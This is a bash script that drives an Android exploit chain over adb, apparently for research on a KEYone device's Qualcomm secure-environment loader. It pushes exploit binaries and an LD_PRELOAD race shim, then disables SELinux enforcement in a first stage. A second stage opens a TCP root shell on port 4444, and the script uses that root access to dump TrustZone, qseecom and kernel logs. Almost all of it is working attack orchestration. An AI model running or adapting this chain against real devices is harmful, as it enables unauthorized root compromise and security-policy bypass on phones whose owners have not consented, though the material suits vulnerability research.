#!/bin/bash
# Race cycle: boot -> gate -> stage1; pre-start a qsee3 client with the
# libloadrace shim that loads several firmware TAs; then win stage2 with
# ghostlock-rootsh (also gives a TCP root shell for collection).
# Env: APATH (default /firmware/image), SEQ (comma list), HAMMER_APPS,
#      RACE_OFF, RACE_LEN, PORT.
cd /home/dev/deeps/keyone-re || exit 1
APATH=${APATH:-/firmware/image}
SEQ=${SEQ:-isdbtmm,securemm}
RACE_PLAN=${RACE_PLAN:-01}
RACE_OFF=${RACE_OFF:-0}
RACE_LEN=${RACE_LEN:-0x800}
RACE_MODE=${RACE_MODE:-hammer}
GATE_MAX=${GATE_MAX:-100}
TRIES=${TRIES:-4}
PORT=${PORT:-4444}
echo "=== race cycle start $(date) path=$APATH seq=$SEQ plan=$RACE_PLAN mode=$RACE_MODE off=$RACE_OFF len=$RACE_LEN tries=$TRIES ==="
timeout 300 adb wait-for-device || { echo PRE_NO_DEVICE; exit 2; }
adb push tools/qsee_client /data/local/tmp/qsee3 >/dev/null || echo PUSH_QSEE_FAIL
adb push tools/libloadrace.so /data/local/tmp/libloadrace.so >/dev/null || echo PUSH_RACE_FAIL
adb push tools/wait_mem.sh /data/local/tmp/wait_mem.sh >/dev/null || echo PUSH_MEM_FAIL
adb push exploits/root-key1/bin/ghostlock-rootsh /data/local/tmp/ghostlock-rootsh >/dev/null || echo PUSH_ROOTSH_FAIL
adb push exploits/root-key1/bin/ghostlock-capA /data/local/tmp/ghostlock-capA >/dev/null || echo PUSH_A_FAIL
adb shell 'chmod 755 /data/local/tmp/qsee3 /data/local/tmp/ghostlock-rootsh /data/local/tmp/ghostlock-capA; chmod 644 /data/local/tmp/libloadrace.so /data/local/tmp/wait_mem.sh'
adb reboot
timeout 300 adb wait-for-device || { echo POST_NO_DEVICE; exit 2; }
timeout 90 adb shell 'i=0; while [ $i -lt 60 ]; do [ "$(getprop sys.boot_completed)" = 1 ] && break; sleep 1; i=$((i+1)); done'
adb shell 'rm -f /data/local/tmp/ghost_written /data/local/tmp/selinux.log /data/local/tmp/client.log /data/local/tmp/client_pid /data/local/tmp/race.log /data/local/tmp/rootshell_up /data/local/tmp/.rootsh /data/local/tmp/ghostlock-rootsh.log /data/local/tmp/root_go; sync'
echo "--- gate ---"
timeout 330 adb shell "sh /data/local/tmp/wait_mem.sh 45000 $GATE_MAX" 2>&1 | tail -4
echo "--- stage1 ---"
adb shell 'nohup /data/local/tmp/ghostlock-selinux > /data/local/tmp/selinux.log 2>&1 &'
timeout 95 adb shell 'i=0; while [ $i -lt 60 ]; do [ -f /data/local/tmp/ghost_written ] && break; sleep 1; i=$((i+1)); done; getenforce' 2>&1 | tail -2
GE=$(timeout 25 adb shell getenforce 2>/dev/null | tr -d '\r')
echo ">>>> GE=[$GE]"
[ "$GE" = "Permissive" ] || { echo NO_WIN; exit 3; }
echo "--- arm client (seq $SEQ @ $APATH, plan $RACE_PLAN mode $RACE_MODE off $RACE_OFF len $RACE_LEN) ---"
adb shell "rm -f /data/local/tmp/client_pid; nohup env LD_PRELOAD=/data/local/tmp/libloadrace.so LD_LIBRARY_PATH=/vendor/lib64:/system/lib64 RACE_PLAN='$RACE_PLAN' RACE_MODE=$RACE_MODE RACE_OFF=$RACE_OFF RACE_LEN=$RACE_LEN /data/local/tmp/qsee3 --wait-signal --ta-wait 0 --path $APATH --seq $SEQ --load-only --tries $TRIES --start-size 65536 > /data/local/tmp/client.log 2>&1 &"
timeout 20 adb shell 'i=0; while [ $i -lt 50 ]; do [ -s /data/local/tmp/client_pid ] && break; sleep 0.2; i=$((i+1)); done; echo armed'
echo "--- stage2 rootsh ---"
adb shell 'cd /data/local/tmp && rm -f rootshell_up; nohup ./ghostlock-rootsh > /data/local/tmp/ghostlock-rootsh.log 2>&1 &'
adb forward tcp:$PORT tcp:$PORT >/dev/null 2>&1 || true
ROOTED=0
for i in $(seq 1 90); do
  if python3 tools/kone.py --check --port "$PORT" >/dev/null 2>&1; then ROOTED=1; break; fi
  sleep 2
done
echo ">>>> ROOTED=$ROOTED"
if [ "$ROOTED" = 1 ]; then
  echo "--- root collection ---"
  python3 tools/kone.py --port "$PORT" 'id; getenforce; echo ---PS; ps -A 2>/dev/null | grep -iE "qsee|keymaster|vndbinder" | head -20; echo ---FD; ls -l /proc/*/fd 2>/dev/null | grep -i qseecom | head -20' 2>&1 | head -60
fi
echo "--- wait for client loads ---"
for i in $(seq 1 60); do
  n=$(adb shell 'grep -ac "load-only:\|start(.*=\|seq load" /data/local/tmp/client.log 2>/dev/null' 2>/dev/null | tr -d '\r')
  [ -n "$n" ] && [ "$n" -ge 4 ] && break
  sleep 2
done
timeout 90 adb shell 'echo "=== client"; cat /data/local/tmp/client.log 2>/dev/null | tail -80; echo "=== race"; cat /data/local/tmp/race.log 2>/dev/null | tail -60; echo "=== logcat"; logcat -d 2>/dev/null | grep -iE "QSEECOMAPI|Loading image|ION mem|already loaded|not loaded|start_app|load_app|Listener Svc" | tail -40; echo "=== dmesg"; dmesg 2>/dev/null | grep -iE "qseecom|scm" | tail -25' 2>&1
if [ "$ROOTED" = 1 ]; then
  echo "--- root post ---"
  python3 tools/kone.py --port "$PORT" 'echo ---clientroot; tail -60 /data/local/tmp/client.log; echo ---race; tail -60 /data/local/tmp/race.log; echo ---dmesg; dmesg 2>/dev/null | grep -iE "qseecom|scm|app start|failed" | tail -40; echo ---tz; mkdir -p /data/local/tmp/dbg; mount -t debugfs none /data/local/tmp/dbg 2>/dev/null; for f in qsee_log log; do echo "## $f"; cat /data/local/tmp/dbg/tzdbg/$f 2>/dev/null | tail -40; done' 2>&1 | head -180
fi
echo "=== race cycle end $(date) ==="
